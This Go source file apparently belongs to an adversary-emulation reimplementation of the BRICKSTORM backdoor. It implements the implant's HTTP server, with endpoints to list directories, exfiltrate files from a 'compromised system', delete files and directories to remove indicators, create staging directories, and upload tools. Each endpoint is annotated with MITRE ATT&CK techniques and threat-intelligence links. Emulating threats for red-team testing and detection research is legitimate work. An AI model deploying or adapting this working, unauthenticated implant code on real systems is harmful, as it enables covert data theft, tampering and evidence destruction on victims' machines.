package webserver

import (
	"context"
	"encoding/json"
	"fmt"
	"brickstorm/logger"
	"brickstorm/wssotp/pkg/webserver/webserver_util"
	"io"
	"io/ioutil"
	"net/http"
	"os"
	"strconv"
	"strings"
	"time"

	"github.com/gorilla/mux"
)

var (
	Server *http.Server
	BUFFER = make([]byte, 1024*1024) // 1MB
)

type FileRequest struct {
	Name string `json:"name"`
}

type ExfilRequest struct {
	Path   string `json:"path"`
	Offset int64  `json:"offset"`
}

func Start(listenAddress string) {
	r := mux.NewRouter()
	r.HandleFunc("/api/file/list-dir", ListDir).Methods("POST")
	r.HandleFunc("/api/file/get-file", GetFile).Methods("POST")
	r.HandleFunc("/api/file/delete-dir", DeleteDir).Methods("POST")
	r.HandleFunc("/api/file/delete-file", DeleteFile).Methods("POST")
	r.HandleFunc("/api/file/mkdir", MakeDir).Methods("POST")
	r.HandleFunc("/api/file/put-file", PutFile).Methods("POST")

	Server = &http.Server{
		Addr:         listenAddress,
		WriteTimeout: time.Second * 15,
		ReadTimeout:  time.Second * 15,
		IdleTimeout:  time.Second * 60,
		Handler:      r,
	}

	// start server in go routine
	go func() {
		if err := Server.ListenAndServe(); err != nil && err != http.ErrServerClosed {
			if strings.Contains(err.Error(), fmt.Sprintf("listen tcp %s: bind: address already in use", listenAddress)) {
				logger.Warning(err)
				return
			} else {
				logger.Error(err)
			}
		}
	}()
}

func Stop() {
	emptyContext := context.Background()
	if err := Server.Shutdown(emptyContext); err != nil {
		logger.Error("Web Server failed to shut down: ", err.Error())
	}
}

/*
ListDir

	About:
		Web server endpoint that lists the contexts of a directory on the compromised system. The
		directory name to search is supplied in the "name" field of the POST request.
	MITRE ATT&CK Techniques:
		T1083: File and Directory Discovery
	CTI:
		https://www.cisa.gov/news-events/analysis-reports/ar25-338a
		https://cloud.google.com/blog/topics/threat-intelligence/ivanti-post-exploitation-lateral-movement
		https://blog.nviso.eu/wp-content/uploads/2025/04/NVISO-BRICKSTORM-Report.pdf
*/
func ListDir(w http.ResponseWriter, r *http.Request) {
	req, err := ioutil.ReadAll(r.Body)
	if err != nil {
		logger.Error("Web server error parsing request body: ", err.Error())
		w.WriteHeader(http.StatusInternalServerError)
		w.Write(webserver_util.CreateDataResponseJSON(webserver_util.RESP_STATUS_FAILURE, err.Error()))
		return
	}

	var dirRequest FileRequest
	err = json.Unmarshal(req, &dirRequest)
	if err != nil {
		logger.Error("Web server error parsing request body: ", err.Error())
		w.WriteHeader(http.StatusInternalServerError)
		w.Write(webserver_util.CreateDataResponseJSON(webserver_util.RESP_STATUS_FAILURE, err.Error()))
		return
	}

	// Get the directory contents
	entries, err := os.ReadDir(dirRequest.Name)
	if err != nil {
		logger.Error("Web server error enumerating requested directory: ", err.Error())
		w.WriteHeader(http.StatusInternalServerError)
		w.Write(webserver_util.CreateDataResponseJSON(webserver_util.RESP_STATUS_FAILURE, err.Error()))
		return
	}
	var fileNames []string
	for _, entry := range entries {
		fileNames = append(fileNames, entry.Name())
	}
	w.Write(webserver_util.CreateFileInfoResponseJSON(webserver_util.RESP_SUCCESS_CODE, fileNames))
}

/*
GetFile

	About:
		Web server endpoint that exfiltrates a file from the compromised system. The
		file to exfil and offset are supplied in the "path" and "offset" fields of the request.
	MITRE ATT&CK Techniques:
		T1041: Exfiltration Over C2 Channel
	CTI:
		https://www.cisa.gov/news-events/analysis-reports/ar25-338a
		https://cloud.google.com/blog/topics/threat-intelligence/ivanti-post-exploitation-lateral-movement
		https://blog.nviso.eu/wp-content/uploads/2025/04/NVISO-BRICKSTORM-Report.pdf
*/
func GetFile(w http.ResponseWriter, r *http.Request) {
	req, err := ioutil.ReadAll(r.Body)
	if err != nil {
		logger.Error("Web server error parsing request body: ", err.Error())
		w.WriteHeader(http.StatusInternalServerError)
		w.Write(webserver_util.CreateDataResponseJSON(webserver_util.RESP_STATUS_FAILURE, err.Error()))
		return
	}

	var exfilReq ExfilRequest
	err = json.Unmarshal(req, &exfilReq)
	if err != nil {
		logger.Error("Web server error parsing request body: ", err.Error())
		w.WriteHeader(http.StatusInternalServerError)
		w.Write(webserver_util.CreateDataResponseJSON(webserver_util.RESP_STATUS_FAILURE, err.Error()))
		return
	}

	// Open the file
	logger.Info(fmt.Sprintf("WEB SERVER: Retrieving requested file at offset %d: %s", exfilReq.Offset, exfilReq.Path))
	file, err := os.Open((exfilReq.Path))
	if err != nil {
		logger.Error("Web server error opening requested file: ", err.Error())
		w.WriteHeader(http.StatusInternalServerError)
		w.Write(webserver_util.CreateDataResponseJSON(webserver_util.RESP_STATUS_FAILURE, err.Error()))
		return
	}
	defer file.Close()

	// Read the file
	n, err := file.ReadAt(BUFFER, exfilReq.Offset)
	if err != nil && err != io.EOF {
		logger.Error("Web server error reading requested file: ", err.Error())
		w.WriteHeader(http.StatusInternalServerError)
		w.Write(webserver_util.CreateDataResponseJSON(webserver_util.RESP_STATUS_FAILURE, err.Error()))
		return
	}
	w.Write(BUFFER[:n])
}

/*
DeleteDir

	About:
		Web server endpoint that deletes a directory on the compromised system. The
		directory name to delete is supplied in the "name" field of the POST request.
	MITRE ATT&CK Techniques:
		T1070.004: Indicator Removal: File Deletion
	CTI:
		https://www.cisa.gov/news-events/analysis-reports/ar25-338a
		https://cloud.google.com/blog/topics/threat-intelligence/ivanti-post-exploitation-lateral-movement
		https://blog.nviso.eu/wp-content/uploads/2025/04/NVISO-BRICKSTORM-Report.pdf
*/
func DeleteDir(w http.ResponseWriter, r *http.Request) {
	req, err := ioutil.ReadAll(r.Body)
	if err != nil {
		logger.Error("Web server error parsing request body: ", err.Error())
		w.WriteHeader(http.StatusInternalServerError)
		w.Write(webserver_util.CreateDataResponseJSON(webserver_util.RESP_STATUS_FAILURE, err.Error()))
		return
	}

	var dirRequest FileRequest
	err = json.Unmarshal(req, &dirRequest)
	if err != nil {
		logger.Error("Web server error parsing request body: ", err.Error())
		w.WriteHeader(http.StatusInternalServerError)
		w.Write(webserver_util.CreateDataResponseJSON(webserver_util.RESP_STATUS_FAILURE, err.Error()))
		return
	}

	if err := os.RemoveAll(dirRequest.Name); err != nil {
		logger.Error("Web server error deleting requested directory: ", err.Error())
		w.WriteHeader(http.StatusInternalServerError)
		w.Write(webserver_util.CreateDataResponseJSON(webserver_util.RESP_STATUS_FAILURE, err.Error()))
		return
	}
	w.Write(webserver_util.CreateDataResponseJSON(webserver_util.RESP_SUCCESS_CODE, webserver_util.CMD_SUCCESS_MSG))
}

/*
DeleteFile

	About:
		Web server endpoint that deletes a file on the compromised system. The
		file name to delete is supplied in the "name" field of the POST request.
	MITRE ATT&CK Techniques:
		T1070.004: Indicator Removal: File Deletion
	CTI:
		https://www.cisa.gov/news-events/analysis-reports/ar25-338a
		https://cloud.google.com/blog/topics/threat-intelligence/ivanti-post-exploitation-lateral-movement
		https://blog.nviso.eu/wp-content/uploads/2025/04/NVISO-BRICKSTORM-Report.pdf
*/
func DeleteFile(w http.ResponseWriter, r *http.Request) {
	req, err := ioutil.ReadAll(r.Body)
	if err != nil {
		logger.Error("Web server error parsing request body: ", err.Error())
		w.WriteHeader(http.StatusInternalServerError)
		w.Write(webserver_util.CreateDataResponseJSON(webserver_util.RESP_STATUS_FAILURE, err.Error()))
		return
	}

	var fileRequest FileRequest
	err = json.Unmarshal(req, &fileRequest)
	if err != nil {
		logger.Error("Web server error parsing request body: ", err.Error())
		w.WriteHeader(http.StatusInternalServerError)
		w.Write(webserver_util.CreateDataResponseJSON(webserver_util.RESP_STATUS_FAILURE, err.Error()))
		return
	}

	if err := os.Remove(fileRequest.Name); err != nil {
		logger.Error("Web server error deleting requested file: ", err.Error())
		w.WriteHeader(http.StatusInternalServerError)
		w.Write(webserver_util.CreateDataResponseJSON(webserver_util.RESP_STATUS_FAILURE, err.Error()))
		return
	}
	w.Write(webserver_util.CreateDataResponseJSON(webserver_util.RESP_SUCCESS_CODE, webserver_util.CMD_SUCCESS_MSG))
}

/*
MakeDir

	About:
		Web server endpoint that creates a directory on the compromised system. The
		directory to create is supplied in the "name" field of the POST request.
	MITRE ATT&CK Techniques:
		T1074.001: Data Staged: Local Data Staging
	CTI:
		https://www.cisa.gov/news-events/analysis-reports/ar25-338a
		https://cloud.google.com/blog/topics/threat-intelligence/ivanti-post-exploitation-lateral-movement
		https://blog.nviso.eu/wp-content/uploads/2025/04/NVISO-BRICKSTORM-Report.pdf
*/
func MakeDir(w http.ResponseWriter, r *http.Request) {
	req, err := ioutil.ReadAll(r.Body)
	if err != nil {
		logger.Error("Web server error parsing request body: ", err.Error())
		w.WriteHeader(http.StatusInternalServerError)
		w.Write(webserver_util.CreateDataResponseJSON(webserver_util.RESP_STATUS_FAILURE, err.Error()))
		return
	}

	var dirRequest FileRequest
	err = json.Unmarshal(req, &dirRequest)
	if err != nil {
		logger.Error("Web server error parsing request body: ", err.Error())
		w.WriteHeader(http.StatusInternalServerError)
		w.Write(webserver_util.CreateDataResponseJSON(webserver_util.RESP_STATUS_FAILURE, err.Error()))
		return
	}

	if err := os.MkdirAll(dirRequest.Name, os.ModePerm); err != nil {
		logger.Error("Web server error creating requested directory: ", err.Error())
		w.WriteHeader(http.StatusInternalServerError)
		w.Write(webserver_util.CreateDataResponseJSON(webserver_util.RESP_STATUS_FAILURE, err.Error()))
		return
	}
	w.Write(webserver_util.CreateDataResponseJSON(webserver_util.RESP_SUCCESS_CODE, webserver_util.CMD_SUCCESS_MSG))
}

/*
PutFile

	About:
		Web server endpoint that creates or overwrites a file on the compromised host. The
		file path is supplied in the "Content-Type" header, the "Append" header is set to "yes"
		or "no" and the file bytes are supplied in the body of the POST request.
	MITRE ATT&CK Techniques:
		T1105: Ingress Tool Transfer
	CTI:
		https://www.cisa.gov/news-events/analysis-reports/ar25-338a
		https://cloud.google.com/blog/topics/threat-intelligence/ivanti-post-exploitation-lateral-movement
		https://blog.nviso.eu/wp-content/uploads/2025/04/NVISO-BRICKSTORM-Report.pdf
*/
func PutFile(w http.ResponseWriter, r *http.Request) {
	filePath := r.Header.Get("Content-Type")
	appendHeader := r.Header.Get("Append")

	flags := os.O_CREATE | os.O_WRONLY
	if appendHeader == "yes" {
		flags |= os.O_APPEND
	} else {
		flags |= os.O_TRUNC
	}

	file, err := os.OpenFile(filePath, flags, 0644)
	if err != nil {
		logger.Error("Web server error creating file: ", err.Error())
		w.WriteHeader(http.StatusInternalServerError)
		w.Write(webserver_util.CreateDataResponseJSON(webserver_util.RESP_STATUS_FAILURE, err.Error()))
		return
	}
	defer file.Close()

	bytesWritten, err := io.Copy(file, r.Body)
	if err != nil {
		logger.Error("Web server error writing data to file: ", err.Error())
		w.WriteHeader(http.StatusInternalServerError)
		w.Write(webserver_util.CreateDataResponseJSON(webserver_util.RESP_STATUS_FAILURE, err.Error()))
		return
	}
	defer r.Body.Close()
	w.Write(webserver_util.CreateDataResponseJSON(webserver_util.RESP_SUCCESS_CODE, strconv.FormatInt(bytesWritten, 10)))
}
